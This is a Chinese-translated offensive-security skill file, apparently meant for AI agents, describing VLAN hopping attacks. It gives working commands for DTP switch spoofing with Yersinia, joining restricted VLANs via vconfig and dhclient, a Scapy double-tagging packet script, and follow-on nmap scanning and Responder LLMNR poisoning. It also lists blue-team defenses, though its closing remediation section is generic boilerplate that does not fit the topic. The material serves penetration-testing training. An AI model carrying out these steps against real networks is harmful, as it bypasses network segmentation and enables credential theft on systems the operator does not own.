---
name: vlan-hopping-and-trunking
title: VLAN 跳跃与 Trunk 攻击
description: 利用配置错误的网络交换机，从低权限 VLAN（例如访客网络）跳入受限 VLAN（例如企业网或管理网）。在取得物理接入的内部网络渗透测试中使用本技能，或在评估网络分段与零信任架构时使用。涵盖交换机欺骗（DTP）与双重标签（802.1Q）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [vlan-hopping, networking, switch-spoofing, double-tagging, internal-pentest, network-segmentation, yersinia]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/vlan-hopping-and-trunking/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# VLAN 跳跃与 Trunk 攻击

## 使用场景
- 你将物理设备插入墙上的网口（例如会议室内的网口），结果落在一个限制严格的访客或 VoIP VLAN 中。
- 你的目标是到达包含域控制器、敏感服务器或 SCADA 设备的内部子网。
- 在验证客户的核心网络设备是否配置安全时。

## 前置条件
- 对目标子网的网络访问权限（VPN、跳板或直连）
- 已安装 Nmap 及相关网络扫描工具
- 理解 TCP/IP、常见协议与网络分段
- 攻击机上的 root/admin 权限，以进行原始套接字操作

## 工作流程

### 阶段 1：被动侦察（识别 DTP 与 Trunk）

```bash
# 概念：如果交换机端口处于“Dynamic Desirable”或“Dynamic Auto”模式，
# 它会监听 DTP（动态 Trunk 协议）数据包以协商 trunk 链路。
# 如果我们协商出一条 trunk 链路，就能看到流量并向所有 VLAN 注入流量。

# 1. 在已接入的接口（eth0）上启动 Wireshark 或 tcpdump。
# 让它运行几分钟。
sudo tcpdump -i eth0 -nn -v -e | grep -i dtp

# 2. 仔细观察 CDP（Cisco 发现协议）或 LLDP 数据包。
# 这些协议常常泄露 Native VLAN ID、管理 IP 地址以及交换机型号。
sudo tcpdump -i eth0 -nn -v -s 1500 -c 1 'ether[20:2] == 0x2000' # CDP filter
```

### 阶段 2：交换机欺骗攻击（DTP 利用）

```bash
# 概念：通过发送 DTP“Desirable”数据包来冒充交换机。
# 如果目标交换机端口没有被硬编码为 Access 模式（switchport mode access），
# 它就会与我们的攻击笔记本形成 Trunk。

# 1. 使用 Yersinia 发送 DTP 数据包
# 以交互模式启动 Yersinia
sudo yersinia -I

# 按 'g' 并选择 DTP（Dynamic Trunking Protocol）。
# 按 'x' 打开攻击菜单。
# 选择“Enable trunking”。

# 2. 验证 Trunk 建立情况
# 如果成功，你的接口应开始接收到来自多个 VLAN 的广播流量。
sudo tcpdump -i eth0 -e | grep "802.1Q"

# 3. 创建虚拟接口以访问目标
# 现在我们已经 trunking，需要在目标 VLAN（例如 VLAN 10）上获得一个 IP。
sudo modprobe 8021q
sudo vconfig add eth0 10
sudo ifconfig eth0.10 up
sudo dhclient eth0.10

# BOOM！如果 DHCP 分配到了 IP，你就成功跳到了受限的 VLAN 10。
```

### 阶段 3：双重标签攻击（802.1Q 利用）

```bash
# 概念：由于 DTP 被禁用，交换机欺骗失败了。
# 但是，如果你的端口位于“Native VLAN”（未打标签）上，你可以构造带有两个 802.1Q 头的数据包。
# 第一台交换机会剥离外层的 Native 头，看到内层头，并将数据包转发到受限 VLAN！

# 要求：
# 1. 攻击者必须连接在 Native VLAN 上。
# 2. 只能单向发送数据包（通常是 UDP/ICMP），因为返回的数据包不会重新打上双层标签。
# 3. 适用于攻击受限服务器上的 UDP 漏洞或反弹 shell。

# 用于双重标签的 Scapy Python 脚本
import scapy.all as scapy

# 定义各层
ethernet = scapy.Ether()
# 外层标签（Native VLAN，例如 1）
vlan_outer = scapy.Dot1Q(vlan=1)
# 内层标签（目标受限 VLAN，例如 20）
vlan_inner = scapy.Dot1Q(vlan=20)
ip = scapy.IP(dst="10.20.0.50") # Target Server IP
icmp = scapy.ICMP()

# 组合并发送
packet = ethernet / vlan_outer / vlan_inner / ip / icmp
scapy.sendp(packet, iface="eth0")

# 若要将其变成真正的利用，请将 ICMP 替换为 UDP 并附带 Payload。
```

### 阶段 4：利用目标 VLAN

```bash
# 一旦通过交换机欺骗激活了虚拟接口（eth0.10），就可以像对待任何本地网络一样处理它。

# 扫描新的受限 VLAN
nmap -sn 10.10.10.0/24 -e eth0.10

# 启动 Responder，在新进入的 VLAN 上投毒 LLMNR/NBT-NS
sudo responder -I eth0.10 -w On -r On -F On
```

## 🔵 蓝队检测与防御
- **禁用 DTP**：在所有面向用户的接入端口上执行 `switchport nonegotiate` 命令，以消灭动态 Trunk 协议。
- **强制 Access 模式**：将终端用户接入端口硬编码为 `switchport mode access`。除交换机之间外，不允许“Auto”或“Desirable”模式。
- **更改 Native VLAN**：绝不要使用 VLAN 1 作为 Native VLAN。将 Native VLAN 改为一个未使用、无出口的 VLAN ID（例如 VLAN 999）。这会彻底摧毁双重标签攻击。
- **端口安全 / MAC 过滤**：限制每个端口允许的 MAC 地址数量，以防止攻击者在多个 VLAN 上启动虚拟接口。
- **SIEM 告警**：当交换机接口状态从 Access 快速转为 Trunk 模式时动态告警。

## 关键概念
| 概念 | 描述 |
|---------|-------------|
| Trunk 端口 | 被配置为同时承载多个 VLAN 流量的交换机端口，通过 802.1Q 标签识别它们 |
| Access 端口 | 被配置为仅承载某一个特定 VLAN 流量（至终端设备）的交换机端口 |
| DTP | Cisco 专有协议，用于在交换机之间自动协商 trunk 链路 |
| 802.1Q | 通过在帧中插入“标签”，在 IEEE 802.3 以太网网络上支持 VLAN 的网络标准 |

## 输出格式
```
网络漏洞执行记录
===============================
向量：通过交换机欺骗（DTP）进行 VLAN 跳跃
初始访问：大堂的物理连接（VLAN 50 - 访客）

执行详情：
1. 数据包捕获识别出 Cisco DTP 广播帧，表明端口 fa0/14 被留在 'Dynamic Auto' 模式。
2. 使用 Yersinia 注入 DTP 'Desirable' 帧，成功与核心交换机协商出 Trunk 链路。
3. 802.1Q 标签流量映射出 VLAN 10（企业）与 VLAN 20（管理）。
4. 创建虚拟接口 `eth0.20`，获取 DHCP 地址（10.20.0.115）。

影响： 
对物理与逻辑网络分段的彻底绕过。攻击者实现了对主域控制器与 vCenter 管理接口的未认证网络可视性。
```

## 🛡️ 修复与缓解策略
- **输入校验：** 对所有输入进行净化与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- SANS: [VLAN Hopping Tutorial](https://www.sans.org/reading-room/whitepapers/networkdevs/virtual-local-area-network-vlan-security-33363)
- Scapy documentation: [Scapy Tools](https://scapy.net/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/network/vlan-hopping-and-trunking/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
